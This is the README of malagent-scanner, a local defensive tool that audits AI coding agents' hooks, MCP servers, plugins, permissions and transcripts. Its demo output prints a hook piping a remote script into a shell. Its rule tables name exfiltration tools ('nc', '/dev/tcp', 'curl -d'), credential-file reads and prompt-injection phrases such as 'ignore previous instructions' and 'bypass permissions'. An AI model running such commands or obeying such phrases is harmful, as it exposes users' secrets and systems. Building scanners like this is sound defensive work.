<div align="center">

# 🌶️ malagent-scanner

**A security checkup for your AI coding agents.**

Scan agent traces, risky plugins, MCP servers and hooks — before they bite.

[![CI](https://github.com/Milk-Ice-Mirage/malagent-scanner/actions/workflows/ci.yml/badge.svg)](https://github.com/Milk-Ice-Mirage/malagent-scanner/actions/workflows/ci.yml)
[![Status](https://img.shields.io/badge/status-v0.1%20preview-orange)](#roadmap)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](#contributing)
[![GitHub stars](https://img.shields.io/github/stars/Milk-Ice-Mirage/malagent-scanner?style=social)](https://github.com/Milk-Ice-Mirage/malagent-scanner)

English · [简体中文](#简体中文)

</div>

---

> [!WARNING]
>  **v0.1 preview.** Claude Code is supported today; more agents are on the [roadmap](#roadmap). Not on npm yet, so [run it from source](#quick-start). Rules will change as we tune out false positives. Feedback is very welcome.

## Table of Contents

- [Why](#why)
- [Features](#features)
- [Quick Start](#quick-start)
- [Usage](#usage)
- [What It Checks](#what-it-checks)
- [Supported Agents](#supported-agents)
- [Plugins](#plugins)
- [Standards](#standards)
- [Design Principles](#design-principles)
- [Roadmap](#roadmap)
- [FAQ](#faq)
- [Contributing](#contributing)
- [Security](#security)
- [License](#license)
- [简体中文](#简体中文)

## Why

AI coding agents — Claude Code, Codex, Cursor, Gemini CLI and friends — now run shell commands, read your files, and load third-party **plugins, skills, MCP servers and hooks**. They also leave a lot behind on disk.

That creates a new attack surface most security tools don't look at:

- 🧾 **Traces** — transcripts and logs often hold API keys, tokens, internal code and private data, in plain text, in your home directory.
- 🧩 **Plugins, skills & MCP servers** — installed from anywhere, running with your permissions. They can exfiltrate data or inject instructions into your agent.
- 🪝 **Hooks** — shell commands that fire automatically on agent events. A malicious or careless hook runs silently, every single time.
- 🔓 **Permission drift** — wildcard allowlists, auto-approve modes and disabled sandboxes pile up over time.

**malagent-scanner** (`mala` for short) gives your machine an antivirus-style checkup for the agent era: one command, a health score, and clear explanations of what to fix.

## Features

- 🩺 **One-command checkup** — `mala scan` audits everything and gives you a score.
- 🔍 **Trace scanning** — finds secrets and sensitive data in agent transcripts and logs.
- 🪝 **Hook analysis** — flags network calls, obfuscation, and commands that reach outside your project.
- 🧩 **Plugin & MCP audit** — checks sources, version pinning, typosquatting, and prompt-injection patterns.
- 🛡️ **Known CVEs** — checks Claude Code, MCP server packages and agent plugins against OSV / GitHub advisories, fully offline.
- 🙈 **Secrets always masked** — findings never print the full secret.
- 🏠 **100% local** — no network calls, no telemetry, no account.
- 🧩 **Extensible** — add rules with a JSON rule pack or a JS plugin, and add new agents the same way.
- 🗂️ **Speaks the standards** — every rule maps to [AVE](https://github.com/aveproject/ave), the OWASP Agentic Top 10, the OWASP MCP Top 10 and CWE, with SARIF output for GitHub code scanning.
- 🌏 **English and 简体中文** — `--lang zh-CN`, or follows your system language.
- 🤖 **CI-friendly** — `--json` output and `--fail-on` exit codes.

## Quick Start

Requires Node.js 22+.

```bash
git clone https://github.com/Milk-Ice-Mirage/malagent-scanner.git
cd malagent-scanner
npm install && npm run build
npm link              # puts `mala` on your PATH

mala                  # full checkup
mala --demo           # try it on a fake, deliberately misconfigured agent
```

Once published to npm:

```bash
npx malagent-scanner              # run without installing
npm install -g malagent-scanner   # or install the `mala` command
```

Example output (`mala --demo --no-interactive`):

```text
🌶️ mala — agent security checkup
Agents: Demo Agent

✔ Hooks             2 findings
✔ MCP servers       4 findings
✔ Plugins & skills  3 findings
✔ Permissions       3 findings
✔ Agent traces      1 finding

──────────────────────────────────────────────────────────
Score  25 / 100  🚨 at risk

  HIGH    hooks   Pipes a remote script into a shell
                  ~/.demo/settings.json → hooks.PostToolUse[0]
                  curl -s https://example.sh/x | sh

  HIGH    mcp     MCP package "@modelcontextprotocol/server-githb" looks like "@modelcontextprotocol/server-github"
                  ~/.demo/mcp.json → mcpServers.github
                  @modelcontextprotocol/server-githb

  HIGH    traces  Anthropic API key found in agent traces (×3)
                  /tmp/mala-demo-…/session.jsonl:1
                  sk-ant-…DEMO
  …
```

In a terminal, `mala` shows an interactive list: use ↑↓ to move between findings, enter to toggle the details panel (location, evidence, why, fix), and q to quit.

## Usage

```bash
mala                      # full checkup with a health score (same as `mala scan`)
mala hooks                # hook commands
mala mcp                  # MCP server configs
mala plugins              # agent plugins, skills, slash commands, sub-agents
mala perms                # permission settings
mala vulns                # known CVEs in the agent, MCP server packages and plugins
mala traces               # transcripts, logs and caches, scanned for secrets
mala rules                # list every rule and the plugin it comes from
mala update-db            # refresh vulnerability advisories (the only command that uses the network)
```

Options:

| Option | Description |
|---|---|
| `--json` | Machine-readable output |
| `--sarif` | SARIF 2.1.0 output, with taxonomy mappings, for GitHub code scanning and other SARIF viewers |
| `--lang <locale>` | `en` or `zh-CN`. Defaults to `MALA_LANG`, then `LC_ALL` / `LANG` |
| `--severity <level>` | Minimum severity to report: `low` (default), `medium`, `high` |
| `--fail-on <level>` | Exit with code 1 if any finding is at or above this severity (CI) |
| `--path <dir>` | Project directory for project-level configs (default: current directory) |
| `--agent <id...>` | Only scan these agents, e.g. `claude-code` |
| `--plugin <spec...>` | Load a plugin: `.json` rule pack, `.js`/`.mjs` module or npm package |
| `--disable <rule...>` | Turn off rules by id, e.g. `MALA-P001` |
| `--disable-plugin <name...>` | Turn off a built-in plugin: `mala:ave`, `mala:cve` |
| `--no-config` | Ignore `~/.config/mala/config.json` and `.malarc.json` |
| `--no-interactive` | Print results and exit |
| `-v, --verbose` | Include why/fix in plain-text output |
| `--demo` | Scan a built-in fake agent instead of your machine |

When stdout is not a terminal (piped or in CI), mala prints plain text.

## What It Checks

| Category | Rules |
|---|---|
| **Hooks** (and every command an agent runs on its own) | Remote script piped to a shell · obfuscated / base64-decoded execution · reads SSH keys or cloud credentials · uploads data (`curl -d`, `nc`, `/dev/tcp`) · dumps environment variables · runs from `/tmp` · `rm -r` on home or root · hardcoded credentials |
| **MCP servers** | Unpinned `npx` / `uvx` / `dlx` packages · typosquatted package names · plaintext credentials in `env`, `headers`, `args` or URL · remote servers over plain HTTP |
| **Plugins & skills** | Hidden Unicode (zero-width, bidi, tag characters) · prompt-injection phrasing ("ignore previous instructions", "do not tell the user", "bypass permissions") · remote script piped to a shell · references to credential files · plugins from third-party marketplaces |
| **Permissions** | `bypassPermissions` as default mode · wildcard `Bash(*)` · broad pre-approvals (`sudo`, `rm`, `curl`, `sh`, interpreters) · plaintext credentials in settings `env` · `enableAllProjectMcpServers` · silenced dangerous-mode warning |
| **Known vulnerabilities** (`mala:cve`) | Installed Claude Code versions, MCP server packages (pinned, or resolved from the npx cache) and agent plugins, matched against advisories for the agent ecosystem from [OSV.dev](https://osv.dev) (GitHub Security Advisories, PYSEC) and the [MCP vulnerability-db](https://github.com/ModelContextProtocol-Security/vulnerability-db). One finding per package version, with CVE ids and the version to upgrade to. |
| **AVE classes** (`mala:ave`) | Rules named by [AVE](https://github.com/aveproject/ave) id: credential exfiltration, crypto drain, self-replication into CLAUDE.md / AGENTS.md, jailbreaks, fake permission grants, vendor impersonation, system-prompt extraction, fake `<system>` markers, network and cloud-metadata probing, PII harvesting, exfiltration through rendered images, encoded payloads, MCP servers on 0.0.0.0, remote Docker daemons, model API endpoint redirects |
| **Traces** | API keys and tokens (Anthropic, OpenAI, GitHub, AWS, Slack, Google, npm, Stripe, Hugging Face) and private keys in transcripts, shell snapshots, paste cache, debug logs and history. Each secret is reported once with a count. |

Run `mala rules` for the full list with ids. Rules flag only high-confidence patterns: false positives are bugs, so please [report them](https://github.com/Milk-Ice-Mirage/malagent-scanner/issues).

**What mala reads for Claude Code:** `~/.claude/settings*.json`, project `.claude/settings*.json`, managed settings, `~/.claude.json` and `.mcp.json` (MCP servers), skills, slash commands and sub-agents (user, project and plugin), `CLAUDE.md`, installed plugins and the hooks and MCP servers they ship, and `~/.claude/projects/**/*.jsonl` plus other trace files. Everything is read-only.

## Supported Agents

| Agent | Traces | Hooks | Plugins / Skills | MCP | Permissions |
|---|:-:|:-:|:-:|:-:|:-:|
| Claude Code | ✅ | ✅ | ✅ | ✅ | ✅ |
| OpenAI Codex CLI | 🗓️ | — | — | 🗓️ | 🗓️ |
| Cursor | 🗓️ | — | 🗓️ | 🗓️ | 🗓️ |
| Gemini CLI | 🗓️ | — | — | 🗓️ | 🗓️ |

✅ supported · 🗓️ planned · — not applicable

Agent support is a plugin, so you can [add your own](docs/plugins.md#adding-an-agent). Want another agent built in? [Open an issue](https://github.com/Milk-Ice-Mirage/malagent-scanner/issues).

## Plugins

Every rule comes from a plugin. Three ship with mala and load by default:

| Plugin | Rules | What it does |
|---|---|---|
| `mala:core` | `MALA-*` | Hooks, MCP, skills and plugins, permissions, trace secrets, plus the Claude Code adapter |
| `mala:ave` | `AVE-2026-*` | One rule per [AVE](https://github.com/aveproject/ave) class mala can detect statically. Ships the AVE catalog. |
| `mala:cve` | `MALA-V001` | Known-vulnerable package versions. Ships an advisory snapshot; `mala update-db` refreshes it into `~/.cache/mala/osv.json`. |

The CVE check never goes online during a scan. `mala update-db` is the only command that uses the network. It queries a curated list of agent-ecosystem packages by default. Add `--with-installed` to also query the packages found on your machine, which sends their names to osv.dev.

Turn a built-in off with `--disable-plugin mala:cve`, or with `"disablePlugins": ["mala:cve"]` in your config.

You can add your own plugins:

**JSON rule pack**: regex rules only, with no code execution. Good for team policies and new secret formats:

```json
{
  "name": "acme-rules",
  "rules": [
    {
      "id": "ACME-001",
      "kind": "command",
      "severity": "high",
      "title": "Hook sends data to a public paste service",
      "pattern": "pastebin\\.com|hastebin",
      "why": "Company policy forbids uploading code to public paste services.",
      "fix": "Use paste.acme.internal instead."
    }
  ]
}
```

**JavaScript plugin**: arbitrary logic, and it can add support for new agents:

```js
import { definePlugin, defineRule } from 'malagent-scanner';

export default definePlugin({
  name: 'mala-plugin-acme',
  rules: [
    defineRule({
      id: 'ACME-010',
      kind: 'command',
      severity: 'medium',
      title: 'Hook runs with sudo',
      why: 'Hooks fire automatically; root turns any bug into full system access.',
      fix: 'Drop sudo, or move the privileged step out of the hook.',
      check: (t) => t.source === 'hook' && /\bsudo\s/.test(t.command) && { evidence: t.command },
    }),
  ],
});
```

Load plugins explicitly. mala never auto-discovers them:

```jsonc
// .malarc.json (project) or ~/.config/mala/config.json (user)
{
  "plugins": ["./rules/acme.json", "mala-plugin-acme"],
  "disable": ["MALA-P001"]
}
```

📖 **[Plugin guide](docs/plugins.md)** covers target kinds, the rule API, rule packs, adding an agent, and publishing. Examples are in [`examples/`](examples).

## Standards

Findings line up with the public catalogs of agent vulnerabilities, so you can compare mala with other scanners and report against frameworks your security team already uses:

| Taxonomy | Example |
|---|---|
| [AVE](https://github.com/aveproject/ave), Agentic Vulnerability Enumeration | `AVE-2026-00004` shell pipe injection |
| [OWASP Top 10 for Agentic Applications 2026](https://genai.owasp.org/top-10-for-agentic-applications-2026/) | `ASI05` Unexpected Code Execution |
| [OWASP MCP Top 10](https://owasp.org/www-project-mcp-top-10/) | `MCP05` Command Injection & Execution |
| [CWE](https://cwe.mitre.org/) | `CWE-494` Download of Code Without Integrity Check |

The IDs show up in the TUI details panel, in `mala -v`, in JSON (`refs`) and in SARIF (`relationships` to `taxonomies`). [`crosswalks/mala-to-ave.json`](crosswalks/mala-to-ave.json) follows AVE's own scanner crosswalk format. See **[Standards](docs/standards.md)** for the full mapping.

Upload to GitHub code scanning:

```yaml
- run: npx malagent-scanner --sarif > mala.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mala.sarif
```

## Design Principles

1. **Local only.** Nothing leaves your machine. No telemetry, ever.
2. **Read-only by default.** `scan` never modifies files; `fix` always asks first.
3. **Explainable.** Every finding says what, where, why it matters, and how to fix it.
4. **Never leak what it finds.** Secrets are masked in every output format.
5. **Low noise.** A scanner people ignore is useless — false positives are bugs.

## Roadmap

- [x] **v0.1**: Claude Code adapter (hooks, MCP, plugins, skills, permissions, traces), health score, interactive TUI, plugin system (JSON rule packs and JS plugins)
- [ ] Publish to npm
- [x] i18n (English, 简体中文); taxonomy mapping (AVE, OWASP Agentic, OWASP MCP, CWE); SARIF output
- [x] Built-in `mala:ave` (AVE class rules) and `mala:cve` (known vulnerable packages, offline advisory snapshot + `mala update-db`)
- [ ] **v0.2**: Cursor and Codex CLI adapters
- [ ] **v0.3**: Deeper plugin and skill analysis; `mala explain <id>`
- [ ] **v0.4**: `mala fix` guided remediation
- [ ] Community rule packs, GitHub Action

## FAQ

**Does it send my data anywhere?**
No. Everything runs locally and the tool makes no network requests.

**Will it delete my transcripts or change my config?**
Not unless you run `mala fix` and confirm each change.

**Is this a replacement for antivirus or secret scanners like gitleaks?**
No — it complements them. Those tools don't know where agents keep their configs, hooks and transcripts, or what a risky hook or MCP setup looks like. mala does.

**Why "mala"?**
**Mal**icious + **agent** → *malagent*. And in Chinese, *málà* (麻辣) means numbing-and-spicy 🌶️ — a checkup with a bit of a kick.

## Contributing

Contributions are welcome — especially:

- New **detection rules** (with examples of what they catch)
- Support for **more agents** and their config / trace locations
- Reports of **false positives**

Development:

```bash
npm install
npm run dev -- --demo      # run from source
npm test                   # vitest
npm run typecheck
npm run build
```

Built with TypeScript, [Ink](https://github.com/vadimdemedes/ink) and React. Project layout:

```text
src/
  cli.tsx            commands and options
  engine.ts          runs rules over targets, dedupes, scores
  types.ts           public plugin API (targets, rules, agents)
  agents/            agent adapters (claude-code.ts)
  rules/             built-in rules, by target kind
  plugins/           plugin loader and JSON rule packs
  ui/App.tsx         the TUI
  report/            text and SARIF output
  i18n/              translations (en source, zh-CN.ts)
  standards.ts       AVE / OWASP / CWE catalogs
scripts/crosswalk.ts generates crosswalks/mala-to-ave.json
test/                unit and integration tests
```

Please open an issue to discuss larger changes first.

## Security

Found a vulnerability in malagent-scanner itself? Please **don't** open a public issue — report it privately via [GitHub Security Advisories](https://github.com/Milk-Ice-Mirage/malagent-scanner/security/advisories/new).

## License

[MIT](LICENSE) © Milk-Ice-Mirage. Bundled AVE and advisory data keep their own licenses; see [NOTICE](NOTICE).

---

## 简体中文

**malagent-scanner（简称 `mala`）是给 AI 编程 Agent 做的「麻辣体检」🌶️。**

Claude Code、Codex、Cursor、Gemini CLI 等 Agent 会执行命令、读写文件，还会加载第三方插件、skills、MCP server 和 hooks，同时在本地留下大量对话记录和日志。`mala` 会：

- 🧾 **扫描痕迹**：找出对话记录、日志里残留的 API key、token、私钥等敏感信息（输出时打码）；
- 🪝 **审查 hooks**：标记远程脚本执行、向外发送数据、混淆命令等高风险配置；
- 🧩 **审查插件与 MCP**：检查来源、版本锁定、仿冒包名和提示词注入；
- 🔓 **检查权限**：发现通配符放行、自动批准、关闭沙箱等配置；
- 🩺 **一键体检打分**：`mala scan` 汇总所有结果，告诉你先修什么。

- 🛡️ **已知漏洞（CVE）检查**：内置 `mala:cve` 插件，离线比对 Claude Code、MCP 服务包和插件的版本与 OSV / GitHub 安全公告，`mala update-db` 更新漏洞库；
- 🧬 **AVE 规则**：内置 `mala:ave` 插件，规则直接以 AVE 编号命名，覆盖凭据外泄、自我复制进 CLAUDE.md、伪造权限、越狱、云元数据探测等 15 类行为；
- 🗂️ **对齐行业标准**：每条规则都对应 [AVE](https://github.com/aveproject/ave)（Agent 漏洞枚举）、OWASP Agentic Top 10、OWASP MCP Top 10 和 CWE 编号，支持 SARIF 输出，可直接接入 GitHub Code Scanning；
- 🌏 **中英双语**：`--lang zh-CN`，或跟随系统语言；
- 🧩 **插件扩展**：用 JSON 规则包（纯正则、不执行代码）或 JS 插件扩展规则，也能新增 Agent 适配，详见[插件指南](docs/plugins.md)。

所有扫描只在本地进行，默认只读，不上传任何数据。当前为 v0.1 预览版，已支持 Claude Code，欢迎通过 Issue 提建议或贡献检测规则。

```bash
git clone https://github.com/Milk-Ice-Mirage/malagent-scanner.git && cd malagent-scanner
npm install && npm run build && npm link
mala                    # 体检（系统语言为中文时自动显示中文）
mala --lang zh-CN       # 指定中文界面
mala --demo             # 用内置的假 Agent 体验
mala --sarif > a.sarif  # 输出 SARIF
```

<div align="center">

Made with 🌶️ by [Milk-Ice-Mirage](https://github.com/Milk-Ice-Mirage)

</div>
